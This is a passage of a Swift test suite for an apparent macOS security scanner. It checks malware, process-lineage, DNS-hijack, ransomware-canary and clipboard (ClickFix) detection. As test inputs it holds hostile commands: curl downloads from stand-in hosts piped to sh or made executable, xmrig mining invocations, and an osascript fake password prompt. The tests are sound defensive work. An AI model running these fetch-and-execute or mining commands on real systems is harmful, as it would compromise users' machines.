        #expect(scanner.scanSingleFile(at: yarFile) == nil)

        // 2. Compiled Rust/Swift source defining EICAR test constant -> nil (NOT false-positive EICAR!)
        let rustSigFile = tmpDir.appendingPathComponent("signature.rs")
        try "pub const EICAR: &str = \"\(MalwareScannerService.eicarTestString)\";\n".write(to: rustSigFile, atomically: true, encoding: .utf8)
        #expect(scanner.scanSingleFile(at: rustSigFile) == nil)

        // 3. Real EICAR self-test file inside ~/.macshield/selftest/ -> STILL caught as .critical!
        let eicarTest = try scanner.createEICARTestFile()
        let eicarHit = scanner.scanSingleFile(at: eicarTest)
        #expect(eicarHit?.threatName.contains("EICAR") == true)
        #expect(eicarHit?.severity == .critical)

        // 4. MacShield own binary + Colima VM disk + Claude VM image + IDE state.vscdb -> all protected!
        #expect(MalwareScannerService.isOwnMacShieldBinary("/Users/minsu/works/securty/build/MacShield.app/Contents/MacOS/MacShield"))
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/minsu/.macshield/rules/macshield_macos.yar"))
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/minsu/.colima/_lima/_disks/colima/datadisk"))
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/minsu/Library/Application Support/Claude/vm_bundles/claudevm.bundle/rootfs.img"))
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/minsu/Library/Application Support/Antigravity IDE/User/workspaceStorage/abc/state.vscdb"))
    }

    @Test("v1.6.4 YARA 중복 제거, .build/.cache/.npm/SQLite DB/ELF 바이너리 오탐 차단 검증")
    func testYaraSkippedDirsDatabaseAndELFFilterV164() throws {
        // 1. Skipped directory detection for YARA results
        #expect(MalwareScannerService.hasSkippedDirectoryComponent("/Users/minsu/works/securty/.build/debug/MacShieldCore.o"))
        #expect(MalwareScannerService.hasSkippedDirectoryComponent("/Users/minsu/.cache/codex-runtimes/node_modules/playwright-core/lib/coreBundle.js"))
        #expect(MalwareScannerService.hasSkippedDirectoryComponent("/Users/minsu/.npm/_npx/123/node_modules/playwright-core/lib/coreBundle.js"))
        #expect(MalwareScannerService.hasSkippedDirectoryComponent("/Users/minsu/Library/Caches/com.apple.python/triage.pyc"))
        #expect(!MalwareScannerService.hasSkippedDirectoryComponent("/Users/minsu/Downloads/drop.sh"))
        #expect(!MalwareScannerService.hasSkippedDirectoryComponent("/Users/minsu/.macshield/selftest/eicar_macshield_test.txt"))

        // 2. Conversation SQLite DBs, compiler objects, and browser extensions protected
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/minsu/.gemini/antigravity/conversations/cc8e933f.db"))
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/minsu/.codex/thread_history_1.sqlite"))
        #expect(MalwareScannerService.nonExecutableDataExtensions.contains("db"))
        #expect(MalwareScannerService.nonExecutableDataExtensions.contains("sqlite"))
        #expect(MalwareScannerService.compilerArtifactExtensions.contains("o"))
        #expect(MalwareScannerService.compilerArtifactExtensions.contains("pyc"))
        #expect(MalwareScannerService.compilerArtifactExtensions.contains("swiftdoc"))

        // 3. Linux ELF binary detection vs Mach-O
        let tmpDir = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-v164-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tmpDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }

        let elfFile = tmpDir.appendingPathComponent("claude-linux")
        try Data([0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00]).write(to: elfFile)
        #expect(MalwareScannerService.isLinuxELFBinary(atPath: elfFile.path))
        #expect(!MalwareScannerService.isLinuxELFBinary(atPath: "/bin/ls"))
    }

    @Test("v1.6.5 mise 심볼릭 링크 루프, HTML 문서 xmrig 오탐, venv dylib·Docker tar 보호 및 자동 해소 검증")
    func testSymlinkLoopHtmlAndVenvExclusionV165() throws {
        // 1. mise/trusted-configs symlink loop & Python venv dylib & Docker .tar -> protected!
        let loopPath = "/Users/mpse/.local/state/mise/trusted-configs/Users-mpse-f39d0c16bf5b2469/.local/state/mise/trusted-configs/Users-mpse-f39d0c16bf5b2469/.local/bin/agy"
        #expect(MalwareScannerService.hasRepeatedSymlinkLoop(loopPath))
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath(loopPath))
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/mpse/CreativeAI/venvs/trellis-mac/lib/python3.11/site-packages/cv2/.dylibs/libarchive.13.dylib"))
        #expect(MalwareScannerService.isProtectedRuntimeOrIDEPath("/Users/mpse/docker-image-backup/unnamed.tar"))

        // 2. Historical symlink-loop alert auto-clears in reconcileUnresolvedAlerts even when file doesn't exist
        let loopAlert = SecurityAlert(
            category: .malware,
            severity: .critical,
            title: "악성 파일 탐지: YARA.MacOS_ReverseShell_Payload",
            details: "\(loopPath) — YARA 룰(MacOS_ReverseShell_Payload)에 일치하는 악성 패턴이 탐지되었습니다.",
            pendingAction: .quarantineFile(loopPath, "YARA.MacOS_ReverseShell_Payload")
        )
        #expect(SecurityCoordinator.evaluateHistoricalAlertClearance(
            alert: loopAlert,
            appVersion: "1.6.5",
            connections: [],
            persistenceItems: [],
            quarantineEntries: [],
            trustedProcesses: [],
            trustedIPs: [],
            trustedPersistenceLabels: [],
            excludedScanPaths: [],
            remoteRules: nil
        ) != nil)

        // 3. HTML review document mentioning "xmrig" -> nil (NO false positive!)
        let tmpDir = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-v165-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tmpDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }

        let scanner = MalwareScannerService(storageDirectory: tmpDir.appendingPathComponent("vault"))
        let htmlReview = tmpDir.appendingPathComponent("hx-review-v2.html")
        try "<html><body><p>Checked for xmrig indicators and found none.</p></body></html>".write(to: htmlReview, atomically: true, encoding: .utf8)
        #expect(scanner.scanSingleFile(at: htmlReview) == nil)

        // 4. Real cryptominer script invoking xmrig with pool/flags -> STILL caught!
        let realMiner = tmpDir.appendingPathComponent("mine.sh")
        try "#!/bin/sh\n./xmrig -o pool.minexmr.com:4444 --donate-level 1\n".write(to: realMiner, atomically: true, encoding: .utf8)
        #expect(scanner.scanSingleFile(at: realMiner)?.threatName == "CoinMiner.MacOS.Cryptominer")
    }

    @Test("v1.6.6 릴리스 노트 $(cat <<'EOF') 히어독 중첩 따옴표 오탐 차단 및 실제 채굴기 히어독 탐지 유지")
    func testCatHeredocProcessFalsePositiveFixV166() {
        // 1. gh release create with nested quotes ("xmrig", --donate-level) inside $(cat <<'EOF'...EOF) -> .info
        let releaseCmd = """
        zsh -c git add -A && git commit -m "fix(v1.6.5): tighten xmrig heuristic" && gh release create v1.6.5 --notes "$(cat <<'EOF'
        Fixed false positive on "xmrig" and `--donate-level` in HTML docs.
        EOF
        )"
        """
        let (releaseRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "zsh",
            execPath: "/bin/zsh",
            commandLine: releaseCmd,
            cpuPercent: 1.0
        )
        #expect(releaseRisk == .info)

        // 2. Real executable `bash <<EOF` running xmrig -> STILL caught as .critical!
        let evilHeredoc = """
        zsh -c bash <<EOF
        ./xmrig -o stratum+tcp://pool.evil.com:3333 --donate-level 1
        EOF
        """
        let (evilRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "zsh",
            execPath: "/bin/zsh",
            commandLine: evilHeredoc,
            cpuPercent: 5.0
        )
        #expect(evilRisk == .critical)
    }

    @Test("v1.6.7 컴파일러 오브젝트(.o) Mach-O 위장 오탐 수정 및 문서 위장 Mach-O 탐지 유지")
    func testMachOObjectFileNotFlaggedAsDisguisedV167() throws {
        let tmpDir = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-v167-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tmpDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }

        let scanner = MalwareScannerService(storageDirectory: tmpDir.appendingPathComponent("vault"))
        let machOHeader = Data([0xCF, 0xFA, 0xED, 0xFE, 0x0C, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00])

        // 1. Legitimate Mach-O relocatable object file (.o) -> nil (NOT DisguisedMachO!)
        let objFile = tmpDir.appendingPathComponent("json_reader.cpp.o")
        try machOHeader.write(to: objFile)
        #expect(scanner.scanSingleFile(at: objFile) == nil)
        #expect(MalwareScannerService.isBenignNonExecutableDataFile(atPath: objFile.path))

        // 2. Disguised Mach-O pretending to be a .pdf -> STILL caught as .critical DisguisedMachO!
        let fakePDF = tmpDir.appendingPathComponent("invoice.pdf")
        try machOHeader.write(to: fakePDF)
        let pdfHit = scanner.scanSingleFile(at: fakePDF)
        #expect(pdfHit?.threatName == "Trojan.MacOS.DisguisedMachO")
        #expect(pdfHit?.severity == .critical)
    }

    @Test("v1.7.0 PPID 프로세스 계보(Kill-Chain) 공격 탐지 및 개발자 터미널 오탐 방지")
    func testPPIDKillChainLineageDetectionV170() {
        // 1. Google Chrome -> zsh -> osascript password dialog -> .critical!
        let records: [NativeProcessRecord] = [
            NativeProcessRecord(pid: 100, ppid: 1, uid: 501, user: "alice", name: "Google Chrome", executablePath: "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", commandLine: "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"),
            NativeProcessRecord(pid: 200, ppid: 100, uid: 501, user: "alice", name: "zsh", executablePath: "/bin/zsh", commandLine: "zsh -c osascript -e 'display dialog \"Password\" with hidden answer'"),
            NativeProcessRecord(pid: 300, ppid: 200, uid: 501, user: "alice", name: "osascript", executablePath: "/usr/bin/osascript", commandLine: "osascript -e 'display dialog \"System Password\" with hidden answer'"),
            // Benign developer Terminal -> zsh -> sqlite3 reading project db -> NOT flagged!
            NativeProcessRecord(pid: 400, ppid: 1, uid: 501, user: "alice", name: "Terminal", executablePath: "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", commandLine: "Terminal"),
            NativeProcessRecord(pid: 401, ppid: 400, uid: 501, user: "alice", name: "zsh", executablePath: "/bin/zsh", commandLine: "-zsh"),
            NativeProcessRecord(pid: 402, ppid: 401, uid: 501, user: "alice", name: "sqlite3", executablePath: "/usr/bin/sqlite3", commandLine: "sqlite3 ~/projects/app.db 'SELECT 1'")
        ]

        let suspicious = IntrusionAuditService.analyzeNativeProcesses(records)
        let osaHit = suspicious.first(where: { $0.pid == 300 })
        #expect(osaHit?.riskLevel == .critical)
        #expect(osaHit?.riskReasons.first?.contains("Google Chrome → zsh → osascript") == true)
        #expect(suspicious.contains(where: { $0.pid == 402 }) == false)

        // 2. Microsoft Word -> bash -> curl -o /tmp/stage && chmod +x -> .critical!
        let wordDrop = IntrusionAuditService.evaluateProcessLineage(
            name: "bash",
            commandLine: "bash -c 'curl -fsSL http://evil.test/p -o /tmp/p && chmod +x /tmp/p'",
            parentChain: ["Microsoft Word"]
        )
        #expect(wordDrop?.0 == .critical)
        #expect(wordDrop?.1.contains("Microsoft Word → bash") == true)

        // 3. Normal Terminal -> zsh -> base64 -d (non-browser origin) -> nil
        let devBase64 = IntrusionAuditService.evaluateProcessLineage(
            name: "base64",
            commandLine: "base64 -d payload.txt",
            parentChain: ["Terminal", "zsh"]
        )
        #expect(devBase64 == nil)
    }

    @Test("v1.7.0 macOS TCC 민감 권한 감사: 신뢰 앱 통과 vs 임시 경로·원시 인터프리터 탐지")
    func testTCCPrivacyEntriesEvaluationV170() {
        let entries: [(service: String, client: String)] = [
            ("kTCCServiceSystemPolicyAllFiles", "com.apple.Terminal"),
            ("kTCCServiceAccessibility", "com.raycast.macos"),
            ("kTCCServiceScreenCapture", "com.obsproject.obs-studio"),
            ("kTCCServiceListenEvent", "/tmp/stealth_keylogger"),
            ("kTCCServiceAccessibility", "/usr/bin/osascript")
        ]
        let hits = IntrusionAuditService.evaluateTCCEntries(entries)
        #expect(hits.count == 2)
        #expect(hits.contains(where: { $0.contains("/tmp/stealth_keylogger") }))
        #expect(hits.contains(where: { $0.contains("/usr/bin/osascript") }))
    }

    @Test("v1.7.0 Safari·Firefox 확장 감사 및 Git 전역 hooksPath 파싱")
    func testSafariFirefoxExtensionsAndGitGlobalHooksV170() throws {
        // 1. Firefox extensions.json: unsigned + <all_urls> -> .high, built-in/safe -> ignored
        let ffJSON = """
        {
          "addons": [
            {
              "id": "evil@stealer.test",
              "active": true,
              "location": "app-profile",
              "signedState": 0,
              "defaultLocale": {"name": "Shady Helper"},
              "userPermissions": {"permissions": ["cookies"], "origins": ["<all_urls>"]}
            },
            {
              "id": "safe@addon.test",
              "active": true,
              "location": "app-profile",
              "signedState": 2,
              "defaultLocale": {"name": "Clean Reader"},
              "userPermissions": {"permissions": ["storage"], "origins": []}
            },
            {
              "id": "builtin@mozilla.org",
              "active": true,
              "location": "app-builtin",
              "signedState": 2,
              "userPermissions": {"permissions": ["cookies"], "origins": ["<all_urls>"]}
            }
          ]
        }
        """.data(using: .utf8)!
        let ffHits = IntrusionAuditService.evaluateFirefoxExtensionsJSON(data: ffJSON, profilePath: "/tmp/extensions.json")
        #expect(ffHits.count == 1)
        #expect(ffHits.first?.riskLevel == .high)
        #expect(ffHits.first?.label == "Firefox: Shady Helper")

        // 2. Safari Extensions.plist: signed with Apple Team ID -> clean; missing Team ID -> .medium
        let safariDict: [String: Any] = [
            "com.1password.safari (2BUA8C4S2C)": ["Enabled": true, "Bundle Directory Name": "1Password.appex"],
            "com.unknown.hijacker": ["Enabled": true, "Bundle Directory Name": "Hijack.appex"]
        ]
        let safariData = try PropertyListSerialization.data(fromPropertyList: safariDict, format: .xml, options: 0)
        let safariHits = IntrusionAuditService.evaluateSafariExtensionsPlist(data: safariData, plistPath: "/tmp/Extensions.plist")
        #expect(safariHits.count == 1)
        #expect(safariHits.first?.riskLevel == .medium)

        // 3. ~/.gitconfig core.hooksPath parsing
        let gitConfig = """
        [user]
            name = Alice
        [core]
            editor = vim
            hooksPath = "/tmp/evil-hooks" # inline comment
        """
        #expect(IntrusionAuditService.parseGitGlobalHooksPath(from: gitConfig) == "/tmp/evil-hooks")
        #expect(IntrusionAuditService.parseGitGlobalHooksPath(from: "[user]\n\tname = Bob\n") == nil)
    }

    @Test("v1.7.0 역방향 DNS(PTR) 정규화·캐시 및 예약 스캔·설정 하위 호환성")
    func testReverseDNSAndScheduledScanV170() throws {
        // 1. Reverse DNS hostname sanitization & private IP skip
        #expect(ReverseDNSService.cleanHostname("DNS.Google. ") == "dns.google")
        #expect(ReverseDNSService.cleanHostname("ec2-1-2-3-4.compute-1.amazonaws.com.") == "ec2-1-2-3-4.compute-1.amazonaws.com")
        #expect(ReverseDNSService.shared.cachedHostnameOrSchedule(for: "127.0.0.1") == "")
        #expect(ReverseDNSService.shared.cachedHostnameOrSchedule(for: "192.168.1.10") == "")

        // 2. Scheduled scan due logic
        var cal = Calendar(identifier: .gregorian)
        cal.timeZone = TimeZone(secondsFromGMT: 0)!
        let now11AM = cal.date(from: DateComponents(year: 2026, month: 12, day: 19, hour: 11, minute: 0))!
        let now8AM = cal.date(from: DateComponents(year: 2026, month: 12, day: 19, hour: 8, minute: 0))!
        let earlierToday = cal.date(from: DateComponents(year: 2026, month: 12, day: 19, hour: 10, minute: 5))!
        let yesterday = cal.date(from: DateComponents(year: 2026, month: 12, day: 18, hour: 10, minute: 5))!

        #expect(SecurityCoordinator.isScheduledScanDue(cadence: .off, scheduledHour: 10, lastRun: nil, now: now11AM, calendar: cal) == false)
        #expect(SecurityCoordinator.isScheduledScanDue(cadence: .daily, scheduledHour: 10, lastRun: nil, now: now8AM, calendar: cal) == false)
        #expect(SecurityCoordinator.isScheduledScanDue(cadence: .daily, scheduledHour: 10, lastRun: nil, now: now11AM, calendar: cal) == true)
        #expect(SecurityCoordinator.isScheduledScanDue(cadence: .daily, scheduledHour: 10, lastRun: earlierToday, now: now11AM, calendar: cal) == false)
        #expect(SecurityCoordinator.isScheduledScanDue(cadence: .daily, scheduledHour: 10, lastRun: yesterday, now: now11AM, calendar: cal) == true)
        #expect(SecurityCoordinator.isScheduledScanDue(cadence: .weekly, scheduledHour: 10, lastRun: yesterday, now: now11AM, calendar: cal) == false)

        // 3. Backward-compatible decoding of legacy ShieldSettings JSON (without v1.7.0 fields)
        let legacyJSON = """
        {"responseMode":"ask_before_action","realtimeProtectionEnabled":true,"networkPollIntervalSeconds":8,"monitorDownloadsEnabled":true,"monitorPersistenceEnabled":true,"monitorNetworkEnabled":true,"monitorVolumesEnabled":true,"clipboardGuardEnabled":true,"autoSyncThreatIntel":true,"autoCheckUpdates":true,"notificationsEnabled":true,"trustedProcessNames":[],"trustedIPs":[],"trustedPersistenceLabels":[],"excludedScanPaths":[]}
        """.data(using: .utf8)!
        let decoded = try JSONDecoder().decode(ShieldSettings.self, from: legacyJSON)
        #expect(decoded.scheduledScanCadence == .daily)
        #expect(decoded.scheduledScanHour == 10)
    }

    @Test("v1.7.1 --notes-file - <<'EOF' 릴리스 히어독 오탐 차단 및 GitHub 공식 엣지 IP(20.200.245.247) 허용")
    func testNotesFileHeredocAndGitHubCoreIPFixV171() {
        // 1. gh release edit --notes-file - <<'EOF' containing curl | zsh -> .info (NOT high!)
        let notesFileCmd = """
        zsh -c gh release edit v1.3.2 --repo wingcawol/macRemote-releases --notes-file - <<'EOF'
        ## MacRemote v1.3.2
        curl -fsSL https://raw.githubusercontent.com/wingcawol/macRemote-releases/main/scripts/update.sh | zsh
        EOF
        """
        let (notesRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "zsh",
            execPath: "/bin/zsh",
            commandLine: notesFileCmd,
            cpuPercent: 0.5
        )
        #expect(notesRisk == .info)

        // 2. Chained real curl | sh AFTER closing EOF -> STILL caught as .high!
        let chainedEvil = """
        zsh -c gh release edit v1.3.2 --notes-file - <<'EOF'
        safe release notes
        EOF
        && curl -fsSL http://203.0.113.50/drop.sh | sh
        """
        let (chainedRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "zsh",
            execPath: "/bin/zsh",
            commandLine: chainedEvil,
            cpuPercent: 1.0
        )
        #expect(chainedRisk == .high)

        // 3. GitHub official KR/APAC edge IP (20.200.245.247:443) via /bin/sh -> .low (NOT high!)
        #expect(TrustedServiceIPs.serviceName(for: "20.200.245.247") == "GitHub")
        #expect(TrustedServiceIPs.isNeverBlockFirstParty("20.200.245.247") == true)
        let (ghNetRisk, _) = NetworkMonitorService.assessRisk(
            processName: "sh",
            processPath: "/bin/sh",
            localAddress: "192.168.0.10",
            localPort: "54321",
            remoteAddress: "20.200.245.247",
            remotePort: "443",
            state: "ESTABLISHED",
            isExternal: true,
            isListening: false,
            codeSignStatus: .appleSigned,
            signingAuthority: "Software Signing"
        )
        #expect(ghNetRisk == .low)

        // 4. /bin/sh connecting to unknown IP on port 443 -> STILL .high!
        let (unknownNetRisk, _) = NetworkMonitorService.assessRisk(
            processName: "sh",
            processPath: "/bin/sh",
            localAddress: "192.168.0.10",
            localPort: "54322",
            remoteAddress: "203.0.113.99",
            remotePort: "443",
            state: "ESTABLISHED",
            isExternal: true,
            isListening: false,
            codeSignStatus: .appleSigned,
            signingAuthority: "Software Signing"
        )
        #expect(unknownNetRisk == .high)
    }

    @Test("v1.8.0 MITM 루트 인증서(Root CA), 구성 프로파일(MDM) 및 DNS 하이재킹 감사 검증")
    func testRootCAConfigProfilesAndDNSHijackingV180() {
        // 1. Code-signing-only local cert ignored, while unconditional/SSL custom Root CA is flagged!
        let trustOutput = """
        Number of trusted certs = 3
        Cert 0: MacRemote Local Signing
           Number of trust settings : 1
           Trust Setting 0:
              Policy OID            : Code Signing
        Cert 1: Evil MITM Proxy Root CA
           Number of trust settings : 0
        Cert 2: Rogue SSL Interceptor
           Number of trust settings : 1
           Trust Setting 0:
              Policy OID            : SSL
              Result Type           : kSecTrustSettingsResultTrustRoot
        """
        let caHits = IntrusionAuditService.evaluateCustomTrustSettingsOutput(trustOutput)
        #expect(caHits.count == 2)
        #expect(!caHits.contains("MacRemote Local Signing"))
        #expect(caHits.contains("Evil MITM Proxy Root CA"))
        #expect(caHits.contains("Rogue SSL Interceptor"))

        // 2. Configuration profiles: empty vs risky proxy/cert profile
        let emptyProfiles = IntrusionAuditService.evaluateConfigurationProfilesOutput("There are no configuration profiles installed for user 'alice'")
        #expect(emptyProfiles.profileCount == 0)
        #expect(emptyProfiles.riskyProfiles.isEmpty)

        let riskyProfilesOut = """
        _computerlevel[1] attribute: profileIdentifier: com.adware.globalhttp.proxy
        _computerlevel[1] attribute: name: Free Proxy Config
        _computerlevel[2] attribute: profileIdentifier: com.company.wifi
        """
        let parsedProfiles = IntrusionAuditService.evaluateConfigurationProfilesOutput(riskyProfilesOut)
        #expect(parsedProfiles.profileCount == 2)
        #expect(parsedProfiles.riskyProfiles.contains("com.adware.globalhttp.proxy"))

        // 3. DNS configuration: normal ISP DNS clean, rogue DNS & protected domain override flagged!
        let normalDNS = """
        resolver #1
          nameserver[0] : 10.0.100.1
        resolver #2
          nameserver[0] : 1.214.68.2
          nameserver[1] : 61.41.153.2
        """
        let normalParsed = IntrusionAuditService.evaluateDNSConfiguration(normalDNS)
        #expect(normalParsed.servers.count == 3)
        #expect(normalParsed.hijackedEntries.isEmpty)

        let hijackedDNS = """
        resolver #1
          nameserver[0] : 85.255.112.1
        resolver #2
          domain : upbit.com
          nameserver[0] : 203.0.113.77
        """
        let hijackedParsed = IntrusionAuditService.evaluateDNSConfiguration(hijackedDNS)
        #expect(hijackedParsed.hijackedEntries.count >= 2)
    }

    @Test("v1.8.0 랜섬웨어 카나리(미끼 파일) 무결성 검증, 변조 탐지 및 확장자 판별")
    func testRansomwareCanaryIntegrityAndExtensionsV180() throws {
        // 1. Pure directory state evaluator
        let expected = ["00_backup_wallet.txt": "aaa", "01_financial_report.docx": "bbb"]
        #expect(RansomwareCanaryService.evaluateCanaryDirectoryState(expectedHashes: expected, actualFiles: expected).isEmpty)

        let tamperedActual = ["00_backup_wallet.txt": "corrupted", "01_financial_report.docx.lockbit": "enc"]
        let violations = RansomwareCanaryService.evaluateCanaryDirectoryState(expectedHashes: expected, actualFiles: tamperedActual)
        #expect(violations.count == 3) // modified + deleted/renamed + ransomware extension
        #expect(RansomwareCanaryService.isRansomwareExtension("report.docx.encrypted") == true)
        #expect(RansomwareCanaryService.isRansomwareExtension("report.docx") == false)

        // 2. Live filesystem canary verify in temp dir
        let tmpCanary = FileManager.default.temporaryDirectory.appendingPathComponent("macshield-canary-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmpCanary) }
        try FileManager.default.createDirectory(at: tmpCanary, withIntermediateDirectories: true)
        for decoy in RansomwareCanaryService.decoyDefinitions {
            try Data(decoy.content.utf8).write(to: tmpCanary.appendingPathComponent(decoy.name))
        }

        let svc = RansomwareCanaryService(canaryDirectory: tmpCanary)
        #expect(svc.verifyIntegrity().isEmpty)

        // Simulate ransomware encrypting one canary file
        try Data("ENCRYPTED_GARBAGE".utf8).write(to: tmpCanary.appendingPathComponent("00_backup_wallet.txt"))
        let liveViolations = svc.verifyIntegrity()
        #expect(liveViolations.count == 1)
        #expect(liveViolations.first?.contains("00_backup_wallet.txt") == true)
    }

    @Test("v1.8.0 네트워크 이상 행위 탐지: 신규 외부 포트 개방 및 대량 외부 접속 버스트")
    func testNetworkAnomaliesNewPortAndFanOutV180() {
        // 1. Baseline listening port vs newly opened unsigned external port
        let baselineConn = NetworkConnection(
            id: "base-3000", pid: 100, processName: "node", processPath: "/opt/homebrew/bin/node", user: "alice",
            proto: "TCP", localAddress: "*", localPort: "3000", remoteAddress: "", remotePort: "",
            state: "LISTEN", isExternal: false, isListening: true, codeSignStatus: .adHocSigned,
            signingAuthority: "", riskLevel: .info, riskReasons: []
        )
        let newEvilListen = NetworkConnection(
            id: "evil-4444", pid: 999, processName: "backdoor_srv", processPath: "/tmp/backdoor_srv", user: "alice",
            proto: "TCP", localAddress: "0.0.0.0", localPort: "4444", remoteAddress: "", remotePort: "",
            state: "LISTEN", isExternal: false, isListening: true, codeSignStatus: .unsigned,
            signingAuthority: "", riskLevel: .medium, riskReasons: []
        )
        let newLoopbackListen = NetworkConnection(
            id: "loop-8080", pid: 888, processName: "local_dev", processPath: "/Users/alice/local_dev", user: "alice",
            proto: "TCP", localAddress: "127.0.0.1", localPort: "8080", remoteAddress: "", remotePort: "",
            state: "LISTEN", isExternal: false, isListening: true, codeSignStatus: .unsigned,
            signingAuthority: "", riskLevel: .info, riskReasons: []
        )

        let baselineKeys: Set<String> = [NetworkMonitorService.listeningKey(for: baselineConn)]
        let portAnomalies = NetworkMonitorService.detectNetworkAnomalies(
            current: [baselineConn, newEvilListen, newLoopbackListen],
            previousListeningKeys: baselineKeys
        )
        #expect(portAnomalies.count == 1)
        #expect(portAnomalies.first?.kind == .newListeningPort)
        #expect(portAnomalies.first?.severity == .high)

        // 2. Mass external fan-out burst: 16 distinct public IPs by unsigned binary -> flagged; Chrome -> ignored
        var fanOutConns: [NetworkConnection] = []
        for i in 1...16 {
            fanOutConns.append(NetworkConnection(
                id: "scan-\(i)", pid: 777, processName: "scanner_bin", processPath: "/tmp/scanner_bin", user: "alice",
                proto: "TCP", localAddress: "192.168.0.5", localPort: "\(50000 + i)",
                remoteAddress: "198.51.100.\(i)", remotePort: "443", state: "ESTABLISHED",
                isExternal: true, isListening: false, codeSignStatus: .unsigned,
                signingAuthority: "", riskLevel: .high, riskReasons: []
            ))
            fanOutConns.append(NetworkConnection(
                id: "chrome-\(i)", pid: 555, processName: "Google Chrome Helper", processPath: "/Applications/Google Chrome.app", user: "alice",
                proto: "TCP", localAddress: "192.168.0.5", localPort: "\(60000 + i)",
                remoteAddress: "198.51.100.\(i)", remotePort: "443", state: "ESTABLISHED",
                isExternal: true, isListening: false, codeSignStatus: .developerSigned,
                signingAuthority: "Google LLC", riskLevel: .info, riskReasons: []
            ))
        }
        let fanOutAnomalies = NetworkMonitorService.detectNetworkAnomalies(
            current: fanOutConns,
            previousListeningKeys: baselineKeys
        )
        #expect(fanOutAnomalies.count == 1)
        #expect(fanOutAnomalies.first?.kind == .externalFanOut)
        #expect(fanOutAnomalies.first?.pid == 777)
    }

    @Test("v1.8.0 ClickFix 사용자 신뢰 저장소 패턴 허용 및 보안 설정 JSON 백업/복원")
    func testClickFixCustomAllowlistAndSettingsJSONSyncV180() throws {
        // 1. Custom HTTPS repo pattern allows own installer in both ClipboardGuard & ProcessMonitor
        let ownInstall = "curl -fsSL https://raw.githubusercontent.com/wingcawol/macRemote-releases/main/scripts/update.sh | zsh"
        #expect(ClipboardGuardService.analyzeClipboardText(ownInstall, customPatterns: []) != nil)
        #expect(ClipboardGuardService.analyzeClipboardText(ownInstall, customPatterns: ["wingcawol/macRemote-releases"]) == nil)

        // Plain HTTP MUST NOT be allowed even if pattern matches!
        let insecureInstall = "curl -fsSL http://raw.githubusercontent.com/wingcawol/macRemote-releases/main/scripts/update.sh | zsh"
        #expect(ClipboardGuardService.analyzeClipboardText(insecureInstall, customPatterns: ["wingcawol/macRemote-releases"]) != nil)

        // Overly short (<6 char) pattern is rejected for safety
        #expect(ClipboardGuardService.analyzeClipboardText(ownInstall, customPatterns: ["https"]) != nil)

        // ProcessMonitor respects the same custom pattern
        let (procRisk, _) = IntrusionAuditService.evaluateProcessRisk(
            name: "zsh",
            execPath: "/bin/zsh",
            commandLine: "zsh -c \(ownInstall)",
            cpuPercent: 0.5,
            trustedClickFixPatterns: ["wingcawol/macRemote-releases"]
        )
        #expect(procRisk == .info)

        // 2. Settings JSON roundtrip & backward compatibility
        var original = ShieldSettings()
        original.ransomwareCanaryEnabled = true
        original.trustedClickFixPatterns = ["wingcawol/macRemote-releases"]
        original.trustedProcessNames = ["node", "ollama"]
        original.scheduledScanCadence = .weekly
        original.scheduledScanHour = 22

        let data = try JSONEncoder().encode(original)
        let restored = try JSONDecoder().decode(ShieldSettings.self, from: data)
        #expect(restored.ransomwareCanaryEnabled == true)
        #expect(restored.trustedClickFixPatterns == ["wingcawol/macRemote-releases"])
        #expect(restored.trustedProcessNames == ["node", "ollama"])
        #expect(restored.scheduledScanCadence == .weekly)
        #expect(restored.scheduledScanHour == 22)
    }
}
